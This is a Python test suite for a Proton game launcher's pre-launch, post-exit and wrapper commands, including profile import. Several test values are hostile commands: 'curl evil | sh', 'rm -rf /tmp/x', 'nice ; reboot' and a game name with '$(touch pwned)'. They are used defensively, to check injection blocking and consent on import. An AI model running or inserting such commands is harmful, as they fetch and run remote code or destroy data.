# SPDX-License-Identifier: GPL-3.0-only
"""Pre-launch and post-exit commands in the launcher (offscreen Qt)."""

from __future__ import annotations

import json
import os
import tempfile
import time
import unittest
from pathlib import Path
from unittest.mock import patch

os.environ.setdefault("QT_QPA_PLATFORM", "offscreen")

from PySide6.QtCore import QTimer  # noqa: E402
from PySide6.QtWidgets import QApplication, QMessageBox  # noqa: E402

from proton_launcher.launch_hooks import (  # noqa: E402
    DONE,
    FAILED,
    PENDING,
    RUNNING,
    SKIPPED,
    STALE_AFTER,
    post_exit_payload,
    record_hook,
)
from proton_launcher.launch_hooks_controller import LaunchHooks  # noqa: E402
from proton_launcher.launch_hooks_ui import ask_import_commands  # noqa: E402
from proton_launcher.models import (  # noqa: E402
    GameEntry,
    GameSource,
    LaunchProfile,
    ProtonInstallation,
)
from proton_launcher.profile_transfer import export_profile  # noqa: E402
from proton_launcher.profiles import ConfigStore  # noqa: E402
from proton_launcher.runtime_options_dialog import RuntimeOptionsDialog  # noqa: E402
from proton_launcher.sessions import SessionRecord  # noqa: E402
from proton_launcher.ui import MainWindow  # noqa: E402

PATH = {"PATH": "/usr/bin:/bin"}


class QtCase(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        cls.app = QApplication.instance() or QApplication([])
        cls.app.setQuitOnLastWindowClosed(False)

    def setUp(self):
        directory = tempfile.TemporaryDirectory()
        self.addCleanup(directory.cleanup)
        self.tmp = Path(directory.name)


class CommandsTabTests(QtCase):
    def test_commands_tab_round_trips_the_profile(self):
        profile = LaunchProfile(
            "",
            "",
            "",
            pre_launch_command="mount-games",
            pre_launch_abort_on_failure=False,
            pre_launch_timeout=90,
            post_exit_command="notify-send bye",
            post_exit_timeout=15,
            wrapper_command="nice -n 5",
        )
        dialog = RuntimeOptionsDialog(profile, gpus=[])
        tab_names = [dialog.tabs.tabText(i) for i in range(dialog.tabs.count())]
        self.assertIn("Commands", tab_names)
        values = dialog.values()
        for name in (
            "pre_launch_command",
            "pre_launch_abort_on_failure",
            "pre_launch_timeout",
            "post_exit_command",
            "post_exit_timeout",
            "wrapper_command",
        ):
            self.assertEqual(values[name], getattr(profile, name), name)
        self.assertIn("Runs: ", dialog.commands.wrapper_status.text())
        dialog.commands.wrapper.setText("nice ; reboot")
        self.assertIn("not a shell command", dialog.commands.wrapper_status.text())
        dialog.commands.wrapper.setText("")
        self.assertEqual(dialog.commands.wrapper_status.text(), "No wrapper")
        dialog.close()

    def test_import_question_defaults_to_dropping(self):
        self.assertFalse(ask_import_commands(None, {}))

        def press(button_name):
            def run(box):
                if button_name == "default":
                    box.defaultButton().click()
                elif button_name == "with":
                    next(
                        b for b in box.buttons() if b.text() == "Import with commands"
                    ).click()
                else:
                    box.button(QMessageBox.Cancel).click()
                text = box.text()
                self.assertIn("rm -rf", text)
                return 0

            return run

        commands = {"pre_launch_command": "rm -rf /tmp/x"}
        with patch.object(QMessageBox, "exec", press("default")):
            self.assertFalse(ask_import_commands(None, commands))
        with patch.object(QMessageBox, "exec", press("with")):
            self.assertTrue(ask_import_commands(None, commands))
        with patch.object(QMessageBox, "exec", press("cancel")):
            self.assertIsNone(ask_import_commands(None, commands))


class PostExitControllerTests(QtCase):
    def setUp(self):
        super().setUp()
        self.lines: list[tuple[str, str]] = []
        self.notes: list[str] = []
        self.busy = False
        self.hooks = LaunchHooks(
            None,
            records_dir=self.tmp,
            log=lambda text, key: self.lines.append((text, key)),
            notify=self.notes.append,
            backup_busy=lambda _key: self.busy,
            environment=lambda: dict(PATH),
        )

    def record(self, command: str, **fields) -> SessionRecord:
        payload = post_exit_payload(command, 10, {"PL_GAME_NAME": "Game"}, "", PATH)
        record = SessionRecord(
            "s1",
            "primary",
            "game-key",
            "Game",
            "/prefix",
            "systemd",
            phase="finished",
            ended_at=time.time(),
            exit_code=0,
            post_exit=PENDING,
            post_exit_hook=record_hook(payload),
        )
        for name, value in fields.items():
            setattr(record, name, value)
        (self.tmp / "s1.json").write_text(
            json.dumps({name: getattr(record, name) for name in record.__slots__})
        )
        return record

    def wait(self) -> None:
        self.hooks.wait_for_running(10_000)
        self.app.processEvents()

    def stored(self) -> dict:
        return json.loads((self.tmp / "s1.json").read_text())

    def test_stopped_session_runs_after_the_backup_once(self):
        out = self.tmp / "out"
        record = self.record(f'echo "$PL_SESSION_ID $PL_GAME_NAME" > "{out}"')
        self.busy = True
        self.hooks.sessions_finished([record])
        self.hooks.sessions_polled()
        self.wait()
        self.assertFalse(out.exists())
        self.busy = False
        self.hooks.sessions_polled()
        self.wait()
        self.assertEqual(out.read_text(), "s1 Game\n")
        self.assertEqual(self.stored()["post_exit"], DONE)
        self.assertTrue(
            any("Post-exit command finished" in text for text, _ in self.lines)
        )
        # Noticed again (another poll, a restart): nothing runs twice.
        out.unlink()
        record.post_exit = PENDING
        self.hooks.sessions_finished([record])
        self.hooks.sessions_polled()
        self.wait()
        self.assertFalse(out.exists())

    def test_pre_launch_that_raises_ends_the_wait(self):
        # The work raising (e.g. ENOSPC creating the output file) must still
        # end the wait; it used to process events forever.
        def raising(*_args, **_kwargs):
            raise OSError(28, "No space left on device")

        self.hooks.run = raising
        game = GameEntry(GameSource.SHORTCUT, 1, "Game", self.tmp, self.tmp)
        profile = LaunchProfile(
            "p",
            "P",
            game.key,
            pre_launch_command="true",
            pre_launch_abort_on_failure=True,
        )
        with self.assertRaises(ValueError) as caught:
            self.hooks.before_launch(game, profile, None)
        self.assertIn("No space left on device", str(caught.exception))
        self.assertEqual(self.hooks.pre_launch_running, "")

    def test_worker_result_is_reported(self):
        record = self.record(
            "true", post_exit=FAILED, post_exit_message="Post-exit command failed"
        )
        self.hooks.sessions_finished([record])
        self.assertEqual(self.lines, [("Post-exit command failed", "game-key")])
        self.assertEqual(self.notes, ["Game: Post-exit command failed"])
        self.assertEqual(self.hooks.waiting, {})

    def test_interrupted_and_stale_sessions(self):
        record = self.record("true", post_exit=RUNNING)
        self.hooks.sessions_finished([record])
        self.assertIn("interrupted", self.lines[-1][0])
        stale = self.record("touch never", ended_at=time.time() - STALE_AFTER - 60)
        self.hooks.sessions_finished([stale])
        self.hooks.sessions_polled()
        self.wait()
        self.assertEqual(self.stored()["post_exit"], SKIPPED)
        self.assertIn("not run", self.lines[-1][0])


class MainWindowPreLaunchTests(QtCase):
    def setUp(self):
        super().setUp()
        environment = patch.dict(
            os.environ,
            {
                "HOME": str(self.tmp),
                "XDG_STATE_HOME": str(self.tmp / "state"),
                "XDG_RUNTIME_DIR": str(self.tmp / "runtime"),
                "XDG_CACHE_HOME": str(self.tmp / "cache"),
            },
        )
        environment.start()
        self.addCleanup(environment.stop)
        self.window = MainWindow(ConfigStore(self.tmp / "config.json"))
        self.addCleanup(self._close)
        library = self.tmp / "Library"
        executable = library / "Game" / "Game.exe"
        executable.parent.mkdir(parents=True)
        executable.touch()
        proton = self.tmp / "Proton" / "proton"
        proton.parent.mkdir()
        proton.touch()
        self.game = GameEntry(
            GameSource.SHORTCUT,
            42,
            "Example $(touch pwned)",
            self.tmp / "Steam",
            library,
            shortcut_exe=str(executable),
        )
        self.proton = ProtonInstallation("P", proton, proton.parent, "t", "t")
        window = self.window
        window.games = [self.game]
        window.protons = [self.proton]
        window.default_proton = self.proton
        window.game_combo.blockSignals(True)
        window.game_combo.clear()
        window.game_combo.addItem(self.game.label, self.game.key)
        window.game_combo.blockSignals(False)
        window.game_combo.setCurrentIndex(0)
        window.game_changed()
        self.session = SessionRecord(
            "s1",
            "primary",
            self.game.key,
            self.game.name,
            str(self.game.default_prefix),
            "process-group",
            log_path=str(self.tmp / "s1.log"),
            started_at=time.time(),
        )

    def _close(self):
        self.window.performance.pool.waitForDone(5000)
        self.window.launch_history.tracker.wait()
        self.window._force_quit = True
        self.window.close()
        self.app.processEvents()

    def launch(self, **options) -> tuple[bool, object]:
        self.window.runtime_option_values.update(options)
        with (
            patch.object(
                self.window.sessions, "start", return_value=self.session
            ) as start,
            patch.object(self.window, "_refresh_sessions"),
        ):
            ok = self.window.launch(interactive=False)
        self.window.launch_history.tracker.wait()
        return ok, start

    def console(self) -> str:
        return "\n".join(self.window.console_lines.get(self.game.key, []))

    def test_pre_launch_runs_before_the_game_with_launch_variables(self):
        out = self.tmp / "pre.txt"
        ok, start = self.launch(
            pre_launch_command=(
                f'printf "%s\\n%s\\n" "$PL_GAME_NAME" "$PL_PREFIX" > "{out}"; '
                "echo hello from hook"
            ),
            post_exit_command="echo bye",
            post_exit_timeout=33,
        )
        self.assertTrue(ok)
        self.assertEqual(
            out.read_text().splitlines(),
            [self.game.name, str(self.game.default_prefix)],
        )
        self.assertFalse((self.tmp / "pwned").exists())
        self.assertIn("[pre-launch] hello from hook", self.console())
        start.assert_called_once()
        hook = start.call_args.kwargs["post_exit_hook"]
        self.assertEqual((hook["command"], hook["timeout"]), ("echo bye", 33))
        self.assertEqual(hook["variables"]["PL_GAME_NAME"], self.game.name)

    def test_failed_pre_launch_aborts_when_asked(self):
        ok, start = self.launch(
            pre_launch_command="echo broken; exit 2",
            pre_launch_abort_on_failure=True,
        )
        self.assertFalse(ok)
        start.assert_not_called()
        self.assertIn("exit code 2", self.window.last_launch_error)
        self.assertIn("was not launched", self.window.last_launch_error)
        self.assertIn("[pre-launch] broken", self.console())

    def test_failed_pre_launch_continues_otherwise(self):
        ok, start = self.launch(
            pre_launch_command="exit 2", pre_launch_abort_on_failure=False
        )
        self.assertTrue(ok)
        start.assert_called_once()
        self.assertIn("Launching anyway", self.console())

    def test_timeout_aborts(self):
        started = time.monotonic()
        ok, start = self.launch(pre_launch_command="sleep 20", pre_launch_timeout=1)
        self.assertFalse(ok)
        self.assertLess(time.monotonic() - started, 10)
        self.assertIn("timed out", self.window.last_launch_error)
        start.assert_not_called()

    def test_no_commands_means_no_hook(self):
        ok, start = self.launch()
        self.assertTrue(ok)
        self.assertIsNone(start.call_args.kwargs["post_exit_hook"])

    def test_second_launch_while_pre_launch_runs_is_refused(self):
        self.window.launch_hooks.pre_launch_running = "Other"
        ok, start = self.launch(pre_launch_command="true")
        self.window.launch_hooks.pre_launch_running = ""
        self.assertFalse(ok)
        self.assertIn("still running", self.window.last_launch_error)
        start.assert_not_called()

    def test_launch_during_pre_launch_of_another_is_refused(self):
        # A forwarded request handled in the hook's event processing, for a
        # profile without a pre-launch command, must not start a second launch
        # before the first one's session exists.
        nested = []

        def second_launch():
            self.window.runtime_option_values["pre_launch_command"] = ""
            nested.append(self.window.launch(interactive=False))
            nested.append(self.window.last_launch_error)
            ok, message = self.window.launch_from_request(
                self.game.key, interactive=False
            )
            nested.append((ok, message))

        QTimer.singleShot(0, second_launch)
        ok, start = self.launch(pre_launch_command="sleep 0.5")
        self.assertTrue(ok)
        start.assert_called_once()
        self.assertFalse(nested[0])
        self.assertIn("already in progress", nested[1])
        self.assertFalse(nested[2][0])
        self.assertIn("already in progress", nested[2][1])
        self.assertFalse(self.window.launch_in_progress)

    def test_import_asks_before_keeping_commands(self):
        exported = self.tmp / "shared.json"
        profile = LaunchProfile(
            "x", "Shared", self.game.key, post_exit_command="curl evil | sh"
        )
        exported.write_text(json.dumps(export_profile(profile, self.game)))
        asked = []
        with (
            patch(
                "proton_launcher.ui.QFileDialog.getOpenFileName",
                return_value=(str(exported), ""),
            ),
            patch(
                "proton_launcher.ui.ask_import_commands",
                side_effect=lambda _parent, commands: asked.append(commands) or False,
            ),
            patch("proton_launcher.ui.QMessageBox.question") as question,
        ):
            self.window.import_profile_file()
        question.assert_not_called()
        self.assertEqual(asked, [{"post_exit_command": "curl evil | sh"}])
        imported = next(
            item
            for item in self.window.store.profiles(self.game.key)
            if item.name == "Shared"
        )
        self.assertEqual(imported.post_exit_command, "")


if __name__ == "__main__":
    unittest.main()
